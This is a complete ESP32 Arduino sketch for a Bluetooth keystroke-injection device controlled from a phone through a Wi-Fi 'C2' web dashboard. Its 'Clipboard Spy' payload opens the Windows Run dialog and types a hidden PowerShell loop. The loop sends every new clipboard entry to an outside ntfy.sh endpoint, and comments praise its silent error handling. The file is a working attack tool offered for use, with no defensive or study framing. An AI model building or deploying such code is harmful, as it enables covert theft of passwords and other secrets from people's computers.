#include <BleKeyboard.h>
#include <WiFi.h>
#include <WebServer.h>
#include <BLEDevice.h>   
#include <BLESecurity.h> 

// BLE Keyboard Setup (Target Link)
BleKeyboard bleKeyboard("VORTEX_1000", "VORTEX_LABS", 100);

// Wi-Fi Web Server Setup on Port 80 (Mobile Link)
WebServer server(80);

// Wi-Fi Access Point Credentials
const char* ssid = "VORTEX_ADMIN";
const char* password = "vortex-secure"; 

// The Hacker's Smooth Typing Function
void typeText(String text) {
  for(int i = 0; i < text.length(); i++) {
    bleKeyboard.print(text[i]);
    delay(20); 
  }
}

void pressEnter() {
  bleKeyboard.write(KEY_RETURN);
  delay(1000); 
}

// ==========================================
// 🌐 THE HTML DASHBOARD (Dangerous Red Theme)
// ==========================================
const char* htmlPage = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
  <title>VORTEX C2 PANEL</title>
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <style>
    body { background-color: #0a0a0a; color: #00ff00; font-family: 'Courier New', Courier, monospace; text-align: center; margin: 0; padding: 20px; }
    /* RED DANGEROUS TITLE */
    h1 { color: #ff0000; border-bottom: 2px solid #ff0000; padding-bottom: 10px; text-shadow: 0 0 10px #ff0000, 0 0 20px #8b0000; font-size: 28px; text-transform: uppercase; }
    
    .status-box { border: 1px dashed #00ff00; padding: 10px; margin: 20px 0; background: #111; }
    .btn { background-color: #000; color: #00ff00; border: 2px solid #00ff00; padding: 15px 30px; font-size: 18px; font-weight: bold; cursor: pointer; transition: 0.3s; margin-top: 20px; width: 100%; max-width: 300px; text-transform: uppercase; }
    .btn:hover { background-color: #ff0000; color: #fff; border-color: #ff0000; box-shadow: 0 0 15px #ff0000; }
    .btn:active { transform: scale(0.95); }
    #log { margin-top: 20px; color: #ff3333; font-weight: bold; }
  </style>
</head>
<body>
  <h1>☠️ VORTEX COMMAND CENTER</h1>
  
  <div class="status-box">
    <strong>SYSTEM STATUS:</strong> ONLINE<br>
    <strong>TARGET LINK:</strong> WAITING FOR ACTION
  </div>

  <h2>AVAILABLE PAYLOADS</h2>
  
  <button class="btn" onclick="firePayload('/trigger/clipboard')">📋 Inject Clipboard Spy</button>

  <div id="log"></div>

  <script>
    function firePayload(endpoint) {
      document.getElementById('log').innerText = "Initiating attack sequence...";
      fetch(endpoint)
        .then(response => response.text())
        .then(data => {
          document.getElementById('log').style.color = "#00ff00";
          document.getElementById('log').innerText = data;
        })
        .catch(error => {
          document.getElementById('log').style.color = "#ff3333";
          document.getElementById('log').innerText = "ERROR: Connection Failed!";
        });
    }
  </script>
</body>
</html>
)rawliteral";

// ==========================================
// 🚀 PAYLOAD EXECUTION LOGIC
// ==========================================
void handleClipboardSpy() {
  if (bleKeyboard.isConnected()) {
    Serial.println("Received command from Mobile App. Injecting payload...");
    
    // Open Run dialog (Win + R)
    bleKeyboard.press(KEY_LEFT_GUI); 
    bleKeyboard.press('r');
    delay(100); 
    bleKeyboard.releaseAll();
    delay(800); 

    // 🚨 THE CRASH-PROOF CLIPBOARD SPY
    // Humne 'try { irm ... } catch {}' add kiya hai. 
    // Agar internet band hua toh error nahi aayega, PC silently handle kar lega!
    typeText("powershell -w h -c \"$l=''; while(1){ $c=[string](Get-Clipboard); if($c -ne $l -and $c){ try { irm https://ntfy.sh/vortex_secre_123 -Method Post -Body $c } catch {} ; $l=$c }; sleep 3 }\"");
    pressEnter();

    // Send success message back to mobile screen
    server.send(200, "text/plain", "[SUCCESS] PAYLOAD DEPLOYED TO TARGET!");
  } else {
    // If PC is not connected to Bluetooth
    server.send(200, "text/plain", "[FAILED] TARGET PC NOT CONNECTED TO BLUETOOTH!");
  }
}

void setup() {
  Serial.begin(115200);
  
  // 1. SETUP BLUETOOTH (Target Link)
  bleKeyboard.begin();
  BLESecurity *pSecurity = new BLESecurity();
  pSecurity->setAuthenticationMode(ESP_LE_AUTH_REQ_SC_BOND); 
  pSecurity->setCapability(ESP_IO_CAP_NONE);                 
  pSecurity->setInitEncryptionKey(ESP_BLE_ENC_KEY_MASK | ESP_BLE_ID_KEY_MASK);
  
  // 2. SETUP WI-FI ACCESS POINT (Mobile Control Link)
  WiFi.mode(WIFI_AP);
  WiFi.softAP(ssid, password);
  Serial.println("Wi-Fi Access Point Started!");
  Serial.print("Connect your mobile to Wi-Fi: "); Serial.println(ssid);
  Serial.print("Control Dashboard IP: "); Serial.println(WiFi.softAPIP());

  // 3. SETUP WEB SERVER ROUTES
  server.on("/", HTTP_GET, []() {
    server.send(200, "text/html", htmlPage);
  });
  server.on("/trigger/clipboard", HTTP_GET, handleClipboardSpy);
  
  server.begin();
  Serial.println("VORTEX C2 Server is active and listening...");
}

void loop() {
  // Yeh web server ko zinda rakhta hai taaki wo mobile se commands sun sake
  server.handleClient();
  delay(2);
}